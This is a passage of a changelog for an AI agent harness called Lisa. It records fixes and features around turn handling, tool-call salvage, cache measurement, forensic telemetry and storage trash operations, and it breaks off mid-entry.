# Changelog

All notable changes to the Lisa Harness will be documented in this file.

## [Unreleased]

## [0.7.1] - 2026-12-06

### Added

- Read-only per-check verification-cost report, `/checkcosts`. The command
  aggregates the duration, checked-tree sha, and argv that
  `WorkProductCheck` already persists on the caller's owned work products,
  and groups repeated runs by `(checked_tree_sha, argv)` so an operator can
  read a reuse-eligibility signal. It is report-time aggregation only: the
  command never executes, selects, or skips a check, and keeps no cache.
  Rendering lives in `runtime.check_cost_report`; the handler only owns the
  command surface.

- Stage-checkpoint issuance is now measurable from forensic output. A
  `turn.decision` row that carries a soft pre-exhaustion checkpoint also
  persists `stage_checkpoint_kind` and `stage_checkpoint_step`, the evidence
  allowlist and JSON schema declare both fields (schema version 3), and the
  forensic reader projects and renders them. Rows written before the
  fields landed keep rendering unchanged.

### Changed

- A completion that stops at the token cap (`finish_reason='length'`) with
  visible prose and no tool call now pauses the turn when the mode's yield
  policy allows a pause or names a fallback mode, instead of ending it. The
  bounded partial prose is retained in the paused turn, and the token-cap
  marker is cleared as the continuation snapshot is written so a resume does
  not re-fire the pause. Action modes with no yield escape keep the honest
  terminal break. A stream-repetition circuit-breaker stop
  (`finish_reason='repetition'`) is unchanged: it still ends the turn with
  its bounded sample and no retry, so an operator cannot resume the loop the
  runaway-output guard deliberately stopped.

### Fixed

- Turns no longer end with a "no visible answer" caveat when the model
  writes its tool call into `reasoning_content` instead of emitting it on
  the tool_calls channel. When a completion carries no visible content
  and no tool calls but its reasoning contains the provider's tool-call
  markup naming a tool actually offered this turn (the 2026-12-06 turns
  1435-1438: `glm-5.3:cloud` / `kimi-k3.1-pro:cloud` ended four
  consecutive turns this way on "finish up." with the intended read or
  write never dispatched), the turn continues one iteration with a
  one-shot re-issue directive in the lifecycle briefing and clears the
  provisional reasoning-tail marker so the later completion owns the
  response. A second narrated-only completion ends the turn honestly;
  reasoning that names an unoffered tool, or a completion with visible
  content or real tool calls, never trips the salvage.

- A rejected mid-turn mode handoff no longer strips the turn's tool
  surface. `transition_stage` to the current mode (the 2026-12-06 turn
  1442 convergence failure: nudged to "call transition_stage", the model
  named its own `coding_execute` mode, the gate rejected the
  self-transition, and the dispatch loop committed the rejection's
  pre-initialized empty `tool_schemas` as the turn's surface — 42 offered
  tools silently became 0) now returns the caller's live config and schema
  list unchanged, so the next iteration keeps offering the mode's real
  tools. The turn recovered none of its surface in 0.7.0 and limped 16
  more iterations hallucinating unoffered tool calls from history before
  ending mid-investigation.

## [0.7.0] - 2026-12-05

### Added

- Read-only chain-divergence triage. `ChainVerification` now carries
  `triage` rows and exact `triage_counts`: every divergence is classified
  into exactly one category (malformed entry, missing link, predecessor
  mismatch, unreadable segment, seal-hash mismatch) with its segment,
  1-based line, and turn, so an operator can group the damage without
  parsing prose. Rows are capped at 50; counts are always exact. Triage
  never includes conversation content, and verification stays read-only —
  a broken chain is reported, never repaired, and the store is unchanged.
- Soft pre-exhaustion stage checkpoints. When a workflow step has consumed
  the configured share of its per-step iteration or tool-call allowance
  (``STAGE_CHECKPOINT_ITERATION_RATIO`` / ``STAGE_CHECKPOINT_TOOL_CALL_RATIO``,
  default 0.8, 0 disables), the lifecycle resolver issues one directive per
  step: stop exploratory reads, persist the current durable artifact,
  enumerate completed and remaining work, and hand off with that state (or
  yield a resumable question). The checkpoint fires before the hard per-step
  exhaustion transition and is deliberately not gated by productive-action
  progress — a mode that already landed a verified write is exactly the one
  that must persist and hand off before exhaustion. Hard ceilings (global
  iteration cap, resource-budget exhaustion) keep their honest outcomes.

### Fixed

- Evidence-domain guidance: `coding_*` tools address the repository or
  an owned worktree, `storage.*` tools address the Lisa storage sandbox, and
  a "not found" in one domain is not evidence of absence in the other.
  Missing-file findings must name the domain and resolved path checked;
  ambiguous references require checking both domains or marking the
  finding unverified. Added as a durable debugging-workflow rule (the
  operational mode guidance lives in the external coding pack).
- Startup auto-install now names every failed required pack in the
  startup error, not only the last one. Fail-closed semantics stand (any
  failure aborts startup); with two broken packs the operator previously
  fixed the second and hit the first on the next boot.
- Inactive-pack operations are no longer advertised to the model. The
  operation catalog is process-global (every *installed* pack's
  operations are registered) while activation is per-session, so an
  inactive pack's operations were advertised and then failed at dispatch
  with a "not registered" backend error. The capability projection now
  filters on the session's active-pack owner set — injected per call by
  the host, never stored on shared catalog state — and the existing
  startup warning keeps its role as the operator-facing diagnostic. The
  filter matches both owner id forms (full distribution name and bare
  slug) so an active pack is never dropped over an id-form mismatch.
- Thread-scoped forensic cost reads now join token rows by their persisted
  data-root pseudonym instead of the raw thread stem the writer never
  persists, so per-turn cost is attributed again. The behavioural-signals
  cost-spike scan gets the same fix and the data root it needs to resolve
  the pseudonym. Forensic reads resolve the pseudonym key read-only — a
  read never creates it — and when the key is absent, thread-scoped cost
  is reported as unknown rather than zero or another thread's spend.

- Changed-line coverage floor met for the release delta: the operation
  owner filter now has a test for blank owner ids in the active set, the
  pseudonym secret's create race and creation-failure paths are exercised
  (the loser adopts the winner's key; a hostile ``OSError`` degrades to
  unattributed rows), a corrupted inherited ``GIT_CONFIG_COUNT`` restarts
  the credential-helper append, the per-step checkpoint issuance is
  proven to persist onto turn state inside ``run_turn``, and token-usage
  filtering covers unscoped reads and unattributable rows. No source
  behaviour changed.

## [0.6.1] - 2026-11-22

### Changed

- Main is now the sole integration branch and pull requests must land with
  rebase-and-merge so logical commits stay visible. Every PR validates release
  metadata and builds and checks all distributions before the merge gate.

### Fixed

- Streaming turns now stop sustained sentence-shape repetition with a bounded
  terminal response, preserve the full partial completion in the model-call
  archive, and avoid retrying or synthesizing a forced tool call after the
  circuit breaker stops the stream.
- Required-pack auto-install now prevalidates every spec, requires a pin for
  git sources regardless of the general install-policy environment, and stops
  startup if any required pack fails. Memory mining stops marker advancement
  on marker-write failure and uses a conversation-specific thread-store checkpoint.
- Blocked-turn forensics now identify capability gates, input/output guards,
  task-completion contracts, and missing verified action-tool writes by their
  actual origin. Turn attribution also remains honest for totals, process logs,
  and unattributed records.
- Storage, routing, thread integrity, evidence-envelope, model-call archive,
  turn-replay, sandbox, session, and troubleshooting documentation now state
  their verified implementation boundaries and characterization limits.

## [0.6.0] - 2026-11-19

### Added

- **Storage directory operations, reversible trash, and bounded batches**
  (SDK + MCP + runtime). `lisa-storage` now exposes atomic, no-overwrite
  `storage.move_directory`; `storage.delete_directory` removes empty
  directories by default and supports explicit recursive trash-first deletion
  (or `trash=false` hard deletion); and `storage.purge_trash` drains
  timestamped `.trash/<utc-timestamp>/...` sessions in bounded slices with
  optional RFC 3339 `older_than` filtering. Trash is policy-hidden from
  routine operations and restored by moving the exact `trashed_to` receipt path
  back to its original destination. The same release adds non-transactional,
  explicit-list `delete_files`, `make_dirs`, and `move_files` batches with a
  100-item cap, ordered execution, and per-item receipts. Bare
  `.trash` root deletes are refused (the deny-glob also covers the
  trash root itself) so `purge_trash` stays the only bounded drain;
  batch items can no longer abort the batch on malformed entries
  (the non-transactional contract is now exception-safe); and op error
  text (make_dir, edit, read, write, append, and the model-manifest
  ops) no longer embeds absolute sandbox paths.
  Directory moves and
  recursive hard deletes fail closed when their required platform primitives
  are unavailable; there is no copy fallback or automatic trash purge. The
  canonical contract is in `docs/STORAGE.md`, with the shipped design digest in
  `docs/SPEC/STORAGE-DIRECTORY-OPS.md`. Tests cover move, trash,
  restore, purge, symlink, failure, and batch behavior in the SDK and MCP
  server suites.

- **Dynamic turn-token-envelope compaction cap** (kernel): the intra-turn
  compaction governor's effective window now tightens as the turn spends
  its processed-token envelope, using the same accounting as the budget
  rail (new shared ``kernel.turn_phases._token_accounting`` module —
  processed tokens, remaining envelope, and a diagnostic cache-hit rate).
  At turn start the cap is unchanged (``min(model window, envelope × 0.4)``);
  as uncached input and output are spent, the remaining-envelope cap
  strictly tightens, so a high-output or cache-cold turn compacts and then
  finishes instead of dispatching past its envelope. Cached prefixes were
  already excluded from processed tokens, so high actual cache hits
  naturally leave more headroom; no cache-hit-rate multiplier is applied.
  A numeric-only ``CompactionDiagnostics`` snapshot (raw/effective window,
  envelope, processed, remaining, cached, prompt, cache hit rate, share) is
  emitted once per runner invocation at DEBUG and in epoch INFO logs, never
  containing message content or user data. Boundary tests pin the
  defensive ``remaining_child_ms <= 0`` fail-closed wall branch and the
  ``turn_start_mono <= 0`` unanchored sentinel contract.

- Provider-neutral sandbox **runner** (kernel/runtime): the sandbox capability
  can now execute, not just declare a floor. ``SandboxImplementation`` gains an
  optional ``runner`` (``kernel.sandbox_floor.SandboxRunner``) that a composing
  pack dispatches through: ``build_request`` translates a neutral
  ``SandboxRunRequest`` (argv, cwd, timeout, posture axes - structured, never a
  shell string) into the implementation's own tool parameters, and
  ``interpret_result`` must raise ``SandboxRunnerContractError`` unless the
  result proves the requested containment. The runtime resolves the runner from
  the selected owner in ``_merged_sandbox_floor`` (rejecting a declared runner
  whose tool is absent from the live catalog), publishes it on
  ``ctx.sandbox_runner`` for tools and ``OperationExecutionContext``, and
  forwards it through child dispatches; ``HostServiceHandles.sandbox_runner``
  carries it from host to context. Discovery now treats an entry point
  returning ``None`` as a documented host-scoped opt-out (a Windows sandbox pack
  on Linux) rather than a broken declaration, and validates any declared runner
  against the protocol at load. ``packstest.ToolContextFactory`` gains the
  matching ``sandbox_runner`` field. The coding pack's configured checks were
  the motivating consumer: they hardcoded ``bwrap_run`` and could not run on
  Windows, and now use whatever implementation the session selects. Documented
  in ``docs/PACK_AUTHORING_GUIDE.md`` (the runner contract), the sandbox trust
  workbook, and ``docs/CODING_WORKFLOW.md``.

- Safe-handoff validation follow-up (post-``b7cdfce``): the W3 design
  document now carries its implementation status and honest evidence
  boundaries — the pre-implementation problem statement and sketch are
  marked historical, cache-effect language is scoped to oracle-declared
  request shape plus provider hypothesis, and a measurement protocol
  section records the SPEC-mandated 14-day matched comparison steps
  (none run yet). New tests pin the factored-base wire shape on the
  Anthropic gateway (one explicit breakpoint on the last stable block
  across an S1 swap, unchanged tools payload, blank-tail fallback to
  the S0 anchor) and prove through the real ``run_turn`` handoff path
  that the post-handoff tool surface equals the target mode's Phase-1
  ``build_tool_surface`` output exactly — same schemas, same order, no
  entry-mode union. No production behavior changes.

- Factored stable-base prompt assembly (cache-efficiency Workstream 3
  implementation): an optional ``ContextHooks.assemble_system_prompt_parts``
  hook returns ``(invariant, mode)`` parts; the kernel seeds an S0/S1
  factored stable base and a mid-turn handoff swaps only the mode tail,
  so the invariant head keeps its bytes and its provider cache across
  mode switches. The runtime composes harness + session + copilot
  customizations as the invariant part and mode + stage as the mode
  part; flattening stays byte-identical, and hosts that do not wire the
  hook keep merged-base behavior. The e2e prefix trace now drives the
  real handoff path through ``run_turn``: ``prefix_changed`` with first
  divergence at the mode segment and the carried digest equal to the
  invariant-head shape digest.

- Safe-handoff prompt-layout design (cache-efficiency Workstream 3,
  SPEC §6): ``docs/design-safe-handoff-prompt-layout.md`` inventories
  every prompt component as invariant, mode-variable, ephemeral, or
  provider-specific, states each gateway's cacheable prefix and
  invalidation rules, and declares the expected cache effect of every
  handoff type in ``CacheOracle`` break-reason vocabulary — including
  the honest structural miss that a tool-authorization change at a
  handoff invalidates the provider prefix ahead of the system region on
  current providers, so factoring the stable base pays only on
  same-authorization handoffs and same-mode turn boundaries. The
  equivalence argument (byte-identical flattening for segment-blind
  gateways, additive Anthropic block metadata, no tool union, preserved
  priority/approval semantics) and the follow-up implementation sketch
  are in the document. ``kernel/tests/test_handoff_prefix_trace.py``
  adds the required pre-implementation e2e prefix trace: today's merged
  base shows ``prefix_changed`` at entry 0 on handoff, while the
  factored S0/S1 target keeps the invariant head digest intact. No
  production behavior changes.

- Cache-prefix oracle (cache-efficiency Workstream 4, SPEC §7 criterion
  2): ``kernel/cache_oracle.py`` digests the canonical provider request
  shape — typed system segments, transcript entries, ordered tool
  schemas — on every model iteration and explains each transition with
  an explicit break reason (no prior request, identical, tail append
  only, prefix changed at the first divergent entry, cache expired,
  provider/model changed, tool schemas changed) plus the longest
  still-valid carried digest and per-observation TTL state. Fold and
  compaction evidence comes from the real ``fold_history``/
  ``render_stub`` machinery, and reports carry digests and boundary
  positions, never prompt text. Tests assert every §7 oracle property:
  appended tool results leave the previously cached digest intact,
  folds move the digest only at the rewritten boundary, a fold and a
  compaction at the same boundary cause no duplicate rewrite, mode
  handoff preserves tool availability and schema order, and a
  known-expired cache is distinguished from a changed prefix.

- Baseline replay (cache-efficiency Workstream 4, SPEC §7 criterion 1):
  ``runtime/cache_replay.py`` replays a whole ledger — or any window —
  through the same capture, line-classification, and partition-fold
  readers that back the live cache section, reproducing per-partition
  aggregates with coverage, exclusion, and diagnostic counts beside
  them. Read-only and checkpoint-free; a CLI entry
  (``cache-replay <ledger> [--as-of ISO] [--window-days N] [--json]``)
  reproduces the local 2026-11-12 baseline offline. Tests cover legacy
  and fabricated-zero exclusion, malformed/invalid-UTF-8 rows counted
  as incomplete, full-scan versus rolling-window behavior, and the
  aggregate-only output contract.

- Cache-efficiency Workstream 1 — honest cache measurement. ``/tokens``
  now appends a focused cache section computed at report time only
  (``runtime/cache_report.py``): per-partition cache request-hit proxy
  and cached-token share over a rolling 14-day window, with denominators,
  exclusion counts, and diagnostics shown beside every figure. The
  ledger reader is incremental (``state/cache-measurement/`` checkpoint
  with byte offset, size/inode, and a SHA-256 of the consumed prefix),
  detects truncation/rotation/same-size rewrites, counts malformed
  lines and bad timestamps as incomplete-window diagnostics, and
  degrades to an explicit ``unavailable`` status line on lock, I/O, or
  source-instability failure — never to a fabricated figure, and never
  on the model-call hot path. The pure metric layer
  (``kernel/cache_metrics.py``) trusts a zero cache counter only from
  the nullable-counter era and only off the fabricated-zero
  ``call_site=operation`` producer chain; legacy and fabricated zeros
  are excluded as coverage, never averaged into the rate. Measured-layer
  snapshots stay unwritten while route/prefix identity is unknown —
  expected for the whole current ledger. Producers now stamp the v3
  ``effective_model_data_source`` / ``effective_model_data_version``
  fields (turn loop, forced-final, and off-turn; forwarded from the
  model definition when present), and the off-turn producer no longer
  coerces unsurfaced counters into zeros. The ``/tokens`` lifetime
  cache-read share now divides cached reads by the normalized prompt
  (which already includes them) instead of double-counting them into
  the denominator. Tests: ``kernel/tests/test_cache_metrics.py``,
  ``kernel/tests/test_cache_provenance.py``,
  ``runtime/tests/test_cache_report.py``.
- Durable routing telemetry: two new ``decisions.jsonl`` topics make the
  hint/enforcer lifecycle queryable. ``routing.decision`` is published at
  every hint computation (turn start and post-handoff recompute; a
  withheld computation records ``hint_suppressed`` so "no hint needed"
  is distinguishable from "hint withheld"): ``hint_kind``
  (``planner_escalation`` / ``fork`` / ``handoff`` / ``none`` / ``other``),
  ``hint_targets``, ``hint_injected``, the armed ``forced_kind`` /
  ``forced_targets``, and the model trust fields that decide enforcer
  jurisdiction. ``routing.forced`` is published per forced-action
  synthesis (dispatch override and empty-completion): kind, targets,
  ``non_compliant_dispatches``, ``trigger``, and the model trust
  fields. Both ride the shared ``DecisionTelemetryHandler`` (topics
  ``ROUTING_DECISION_TOPIC`` / ``ROUTING_FORCED_TOPIC``; the runtime
  subscribes both) and were added after the 2026-11-13 turn 1258
  postmortem — "how often is the hint shown vs followed vs overridden
  vs enforced" is now a one-line query over ``decisions.jsonl``
  instead of transcript archaeology. Tests:
  ``kernel/tests/test_turn_decision.py``, ``kernel/tests/test_turn_runner_transitions.py``,
  ``kernel/tests/test_decision_telemetry.py``, and
  ``runtime/tests/test_routing_telemetry_wiring.py``.
- Pack-declared history semantics. A tool's ``.tool.yml`` ``history:`` block,
  or its module's ``history_keys(params, result)`` hook, claims supersession
  ``key``s, ``invalidates`` prefixes, and a ``task``/``turn`` ``scope`` for
  each successful result. The kernel (``kernel.history``) records these
  claims per call and stays the only thing that rewrites model history.
  - **Folding:** a stale result, or a turn-scoped one once its turn ends,
    folds to a one-line stub that always carries the result's ``r<sha256>``
    ref, so no evidence is lost.
  - **When it folds:** mid-turn, a supersession epoch folds only when the
    cache rewrite pays for itself: the model's manifest ``cache_read_price``
    and ``cache_write_price`` (falling back to ``intra_turn_cache_read_share``
    and ``intra_turn_cache_write_share``) price the rewrite against the stale
    bytes the requests still ahead of the amortization window stop
    re-sending. The window is half the requests made so far (the observed
    gap between consecutive folds), capped by the iteration limit, because a
    fold that is followed by another epoch never collects the read savings
    the whole-remaining-turn figure promised. The epoch folds from
    the boundary with the largest saving, so older stale results behind a
    large live span wait. ``history_epoch_min_tokens`` (default 12000) is a
    floor below which no fold is considered. Separately, the mode's new
    ``working_set_tokens`` frontmatter caps the compaction epoch's trigger.
    At turn start, replay folds the lossless thread through the same ledger.
  - **Pack hooks:** ``history_snapshot(ctx, keys)`` keeps a pack's live state
    visible after its records fold. Replay places the snapshots in a
    ``## Pack State`` section of the new user message, never on an earlier
    message, so a changed snapshot cannot break the cached prefix. An ``anchor`` routes a stub's
    dereference to the tool's ``resolve_history_anchor`` and falls back to
    the stored ref. Only anchors the kernel issued, in a ledger record or in
    a stub in the live messages, are served this way.
  - **Approvals:** a host-approved tool call persists its history claims on
    its thread entry, so an operator-approved edit still stales the reads
    it changed.
  - **Templates:** history templates see the call's ``Parameters`` defaults.
    One ``[]`` anywhere in a field path fans the template out
    (``{result.sync.upstream_paths[]}``).
  - **Errors:** an error result claims no keys, but its ``invalidates``
    templates that read only ``{result.*}`` still resolve against its
    ``output_json``. A side effect that landed before the failure, such as
    an auto-rebase before a rejected edit, still stales what it changed.
    Hooks and parameter templates never fire for errors.
  - **e2e:** the new ``history_folded`` oracle asserts that records are refd
    and that snapshots are present.
  - **Tests:** ``kernel/tests/test_history.py``,
    ``kernel/tests/test_history_turn.py``,
    ``kernel/tests/test_intra_turn_compaction.py``,
    ``runtime/tests/test_approval_commands.py``,
    ``sdk/tests/test_tool_history.py``,
    ``runtime/tests/test_thread_replay.py``, and
    ``e2etest/tests/test_harness.py``.

- **The Evidence Envelope** (kernel/runtime/sdk,
  `docs/SPEC/EVIDENCE-ENVELOPE.md`): a versioned, typed format shared by
  every decision-ledger row, joined at call level, and stamped with what
  produced it. ``kernel.evidence`` becomes the single owner of every
  topic's declared payload with write-time allowlists, so a publisher bug
  cannot put prompt, response, or tool-argument content on disk; the
  generated JSON Schemas are committed under ``docs/SPEC/schemas/`` with
  a write-contract warning. ``kernel.call_identity`` mints
  ``call_id``/``dispatch_id`` join keys (identity is
  ``(turn_id, iteration, attempt)``), so a failed dispatch, an approval,
  an off-turn model request, and a token-usage row can each name the
  exact call they belong to; extra calls (stream fallback, truncation
  rescues) are recorded instead of leaving their spend invisible. Every
  execution gets a ``turn_id`` with ``parent_turn_id``/``parent_dispatch_id``
  lineage reaching all publishers and the durable approval ledger — one
  id per execution across pause/resume — and ``build_turn_hooks`` takes
  a required typed ``TurnContextIdentity`` so an unpopulated identity is
  a type error instead of a blank on disk. Host-wide **run manifests**
  record pack versions, content hashes, resolved policy/routing, and the
  model manifest hash (deterministic, no paths or credentials; refreshed
  on reload), and each thread entry stamps its ``run_ref`` and
  ``mode_digest``. The **forensic reader** joins on the envelope keys:
  per-call cost grouping, a delegation tree, and run-manifest change
  surfaces, with legacy rows joined best-effort and newer rows counted
  and excluded, never silently dropped.
  Tests: ``kernel/tests/test_evidence_envelope.py``,
  ``kernel/tests/test_call_identity.py``,
  ``kernel/tests/test_turn_continuation.py``,
  ``runtime/tests/test_run_manifest.py``,
  ``sdk/tests/test_forensics_reader_joins.py``.
- **Model-call response archive** (kernel,
  `docs/SPEC/MODEL-CALL-ARCHIVE.md`): the response for every model call
  is now recorded beside the archived request — in-turn and off-turn,
  including streaming fallbacks, truncation continuations, and expiry or
  error outcomes — through a ``response_recorder`` seam wired by the
  host. ``turn_input.calls[]`` carries ``response_ref`` beside the
  request ref, and a missing response ref reads as an explicit archive
  gap, never a fabricated payload. Streaming facts ride the snapshot;
  THREAD_STORE.md documents the full entry shape.
  Tests: ``kernel/tests/test_model_call_archive.py``.
- **Exact-mode turn replay** (runtime/e2etest/kernel,
  `docs/SPEC/TURN-REPLAY.md`): a recorded turn can be re-executed
  through production code with the model answered from the archive. The
  scripted gateway core moves from ``e2etest`` into
  ``runtime.testing.scripted`` (one implementation, hard cutover), the
  new archive-backed gateway answers each call from the recorded
  request/response snapshots in recorded order, and
  ``runtime.replay`` provides the ``answer_tool_call`` execution
  override seam, the recording loader, and the ``replay_turn`` engine —
  which replays into a scratch data root, never executes tools, and
  produces a structured ``ReplayReport`` (divergences, tool-result
  gaps, response mismatch, effect-receipt mismatch, gateway script
  errors). An e2e **determinism gate** records a real scenario through
  the e2e CLI and replays it, pinning a faithful replay,
  source-data-root isolation, and three negative controls; auxiliary
  (off-turn) calls route on the new explicit ``call_kind`` metadata
  through a second archive queue loaded from the decisions ledger in
  numeric segment order.
  Tests: ``runtime/tests/test_archive_gateway.py``,
  ``runtime/tests/test_replay_engine.py``,
  ``e2etest/tests/test_replay_gate.py``.
- **Validation-recovery hook** (kernel): a tool's ``.tool.yml`` can
  declare ``validation_recovery.content_path`` — an authored Markdown
  resource whose keyed sections render actionable recovery text when
  pre-execution parameter validation rejects a call, appended to the
  bounded pydantic summary through the implementation module's pure
  ``validation_recovery_key(exc)`` classifier. A rendering failure logs
  and keeps the original message — the hook never masks a rejection.
  e2e gains ``ledger_contains``/``ledger_error`` oracles so rejection
  evidence is assertable. Tests:
  ``kernel/tests/test_validation_recovery.py``,
  ``sdk/tests/test_tool_validation_recovery.py``.
- **Provider-candidate catalog with settings composition** (runtime,
  `docs/SPEC/implemented/MODEL-DATA-LAYERS.md`): the hand-maintained
  ``known_models.yaml`` registry is deleted outright (hard cutover).
  ``/models discover`` writes a versioned candidate catalog wrapping
  every provider-published value as ``{source, observed_at, value}``
  (atomic write; a failed probe run never replaces the last good
  catalog); ``compose.py`` composes the operator manifest with the
  catalog — operator > measured > provider > host default — with
  tighten-only IO ceilings, explicit unknowns (never a fabricated
  default), and a migration report that names every unestablished,
  catalog-only, measured-not-pinned, or pinned-not-measured field.
  ``/models apply`` renders the report after promotion; ``/models
  reload`` composes a cold manifest in memory, leaving the operator file
  byte-stable.

### Changed

- **`storage.move_file` is the single model-facing file-move tool.** The
  duplicate core-pack `move_file` wrapper and its default-mode allowlist entry
  are removed. Lisa Storage owns the schema and execution directly, matching
  the other file-storage operations; `runtime/mcp_servers.yaml` publishes the
  operation ambiently as `storage.move_file`. Modes that explicitly allowed
  the old bare `move_file` id must replace it with `storage.move_file`.
- `delete_file` now uses nofollow semantics: a leaf symlink is unlinked
  itself and its target survives. Directory path components are also refused
  by delete and move operations rather than resolved through symlinks.
- **Test-selection escalation narrowed to what a test run can observe**
  (`scripts/check_tests.py`). The commit gate's selector used to run the full
  suite for `typings/` and `.github/` changes; neither can reach pytest
  collection (stubs feed the types check, CI/agent config is owned by the docs
  gate and its own contract tests), so both now skip like documentation paths
  instead of widening every stub or workflow edit to a ~100-second run. The
  base-ref ladder for the committed delta gained `origin/dev`/`dev` ahead of
  `main`: owned coding worktrees branch from `dev`, so without it the delta
  silently included everything dev had advanced past main and escalated on
  paths the branch never touched. A `--max-tier package` cap gives mid-task
  feedback runs their owning package's testpaths without the kernel-consumer
  closure (the uncapped default remains the commit gate's scope). Reason
  strings unify on one "inert change" wording for any skipped-path-only
  change. Documented in `docs/TESTING.md`; asserted by
  `packstest/tests/test_check_tests.py`.
- **Typed turn identity**, so a seam that forgets to populate it fails loudly
  instead of recording a blank (Evidence Envelope §4B). ``build_turn_hooks``
  now takes a required ``runtime.turn_context_identity.TurnContextIdentity`` —
  a frozen, slotted dataclass whose six identity fields are mandatory — and
  reads every identity value off it. The free-form ``context`` dict survives
  only as the mutable out-parameter (``memory_ids``, ``completion``) and is
  never a source of identity; ``.get(...) or ""`` coercion is gone from all 27
  call sites. A caller with genuinely no turn context says so explicitly by
  passing ``NO_TURN_IDENTITY`` rather than omitting an argument. Child lineage
  is built in one place, ``kernel.turn_lineage.child_identity``, shared by both
  spawn sites (``turn_phases/_fork.py``, ``turn_runner/_defaults.py``), so a
  child cannot be constructed with one parent key and not the other. Two
  contract tests assert on rows as *persisted* rather than as modelled, since
  the write allowlist's job is to drop unknown keys and therefore hides both a
  declared-but-unpopulated field and a populated-but-dropped one: the decisions
  ledger sweeps every topic in ``kernel.evidence.TOPIC_SPECS`` through the real
  handler for every publisher of each topic, requiring a non-empty ``turn_id``
  and explicit lineage; the thread store asserts a top-level entry carries its
  ``turn_id`` and no parent keys, and a child entry carries both. Tests:
  ``kernel/tests/test_evidence_envelope.py``,
  ``kernel/tests/test_call_identity.py``,
  ``runtime/tests/test_thread_entry_lineage.py``.

- **One ``turn_id`` per execution** (Evidence Envelope §4 identity
  correctness). A turn that pauses for approval, and the resumed turn the
  host runs from it, keep the id the execution started with instead of
  minting a second one; ``TurnContinuation.turn_id`` now defaults to
  ``mint_turn_id()``, retiring the bare ``uuid4().hex`` dialect so a turn id
  reads as ``turn-``-prefixed like ``call_id`` and ``dispatch_id``. That id
  and its ``parent_turn_id`` / ``parent_dispatch_id`` lineage now reach all
  four telemetry publishers (tool, operation, routing and iteration
  decisions) and the durable approval ledger: the write-time allowlist
  carries the two lineage keys and every topic's ``schema_version`` moved to
  2, so each persisted row states absent lineage as an explicit null. The
  competing ``provenance.kernel_turn_id`` key is gone — the execution id is a
  top-level thread-entry field, and the approval-resume path reads it from
  the paused entry. Fork and delegate children each mint their own id and
  record both parent keys. Tests: ``kernel/tests/test_turn_continuation.py``,
  ``kernel/tests/test_call_identity.py``,
  ``kernel/tests/test_evidence_envelope.py``,
  ``runtime/tests/test_approval_ledger.py``,
  ``runtime/tests/test_thread_rehydrate.py``.

- Reserve **replay** for re-executing recorded work. Rebuilding model history
  is now **rehydration**: the runtime module is `runtime.thread._rehydrate`,
  history folds use `fold_history` / `HistoryFolds`, and context controls use
  `RehydrateControls`. Rename `context.history.replay_max_bytes` to
  `context.history.rehydrate_max_bytes`, `HostConfig.context_budget_replay_max_bytes`
  to `HostConfig.context_budget_rehydrate_max_bytes`, and
  `LISA_CONTEXT_BUDGET_REPLAY_MAX_BYTES` to
  `LISA_CONTEXT_BUDGET_REHYDRATE_MAX_BYTES`. This is a hard cutover with no
  aliases; update session front matter and environment configuration.
  Diagnostic history fields now use the `rehydrate_*` prefix. History
  assembly, folding, redaction, and budgets otherwise behave identically.
  `/last` remains a reprint, not a replay. Stored thread and ledger formats
  are unchanged.
- Mid-turn handoffs from terminal chain steps are allowed again: the
  terminal-step directive no longer fires when ``remaining_steps`` is
  empty after a handoff, so a mode blocked for budget/state reasons can
  hand off for a fresh budget instead of narrating the handoff in prose
  (the 2026-11-12 turn-1247 unexecuted promise). The prohibition still
  applies when the work is actually done.

### Fixed

- Offline token accounting no longer crashes on a cold tiktoken cache:
  `sdk.providers.token_counting` caught only `KeyError` (unknown model),
  so a known encoding whose first-use download fails offline
  (`ConnectionError` fetching `o200k_base`) escaped `count_request_tokens`
  and crashed the turn loop's per-request token accounting — and the
  offline fallback branch of its own test. The loader now degrades to
  the explicit estimate for any load failure, keeping offline turns and
  the suite hermetic (seen 2026-11-19: 1 failed / 2113 passed offline).
- Storage directory/trash hardening now rejects symlinked path components
  during directory delete, ignores timestamp-shaped symlink sessions during
  purge, sanitizes delete/trash/purge OS error text so absolute host paths
  do not leak, counts symlinked directories as removed files, and reports
  whether purgeable sessions remain after attempted deletions. Missing
  intermediate directory components report `directory not found`; recursive
  hard delete fails closed without `dir_fd` unlink/rmdir support. Directory
  and purge operations were kept off the ambient storage tool list and
  remain available only through explicit `storage.*` opt-in.
- Fork fan-outs now honor the parent turn's remaining wall budget, closing
  the delegate/fork parity gap from the 2026-11-18 review: the fork path
  previously armed only the operation timeout, so fork children could
  outlive the parent's wall budget. A new shared helper
  (`kernel.turn_phases._wall_budget`) owns the remaining-wall arithmetic
  for both child kinds; a spent parent (no time beyond the delegation
  grace) returns honest per-target `timeout` results without launching
  doomed children into the registry's hard cancel, and each child's wall
  ceiling is tightened to `min(operation deadline, parent remaining −
  grace)` so its `budget_forces_final` fires first. The fork child
  lineage pass-through (`parent_dispatch_id`) — dead since the fan-out
  closure never forwarded it — is also fixed.
- Compaction spill-on-arrival no longer abbreviates every large tool result
  unconditionally. The turn runner now gates delivery-time spill by the same
  soft-trigger pressure threshold used for intra-turn compaction, so large
  reads stay inline while pressure is low and only spill once the live-array
  estimate crosses the trigger.
- Intra-turn compaction thresholds now apply to an effective window capped
  at `intra_turn_envelope_window_share` (default `0.4`) of the turn's
  processed-token envelope, so 1M-token models compact at 200K instead of
  524K. The soft epoch now runs before each request (covering resumed
  turns) and always projects to a residency budget; without a mode working
  set it previously kept every byte. A resumed paused turn carrying ~410K
  tokens of prior thread reads had exhausted the 1M envelope in three
  cache-cold calls.
- Compaction epochs are sized against the real model window: the soft
  epoch used the mode's working-set figure as a synthetic context window,
  so epochs were rejected once required input passed the fake ceiling
  (13 logged failures) and every successful epoch evicted 0 bytes (19
  logged no-ops). The working set becomes a trigger plus a tool-result
  byte cap; the allocator keeps checking the real model window and
  completion reserve; ref-backed inventory projections are accepted by
  content change instead of message count; provider messages and the
  raw array can no longer disagree after an epoch; and a failed epoch
  retries on 10% growth instead of latching for the rest of the turn.
- The turn loop now enforces a per-turn dereference guard for read-tool
  `ref` expansions. Once dereference calls exceed
  `max_dereference_calls_per_turn` and repeats exceed
  `max_dereference_repeats_per_turn`, the kernel refuses further dereference
  calls and forces a clean synthesis pass instead of burning iterations in
  ref-expansion loops.
- Nested delegates share the parent turn's wall-clock anchor, so a
  nested delegate receives the remaining parent wall budget instead of
  re-arming the full operation timeout — the delegate chain can no
  longer multiply its wall-time allowance with depth.
- Budget scopes refresh after a mid-turn handoff: a new
  ``ExecutionHooks.resolve_capability_limit_for_mode`` seam resolves the
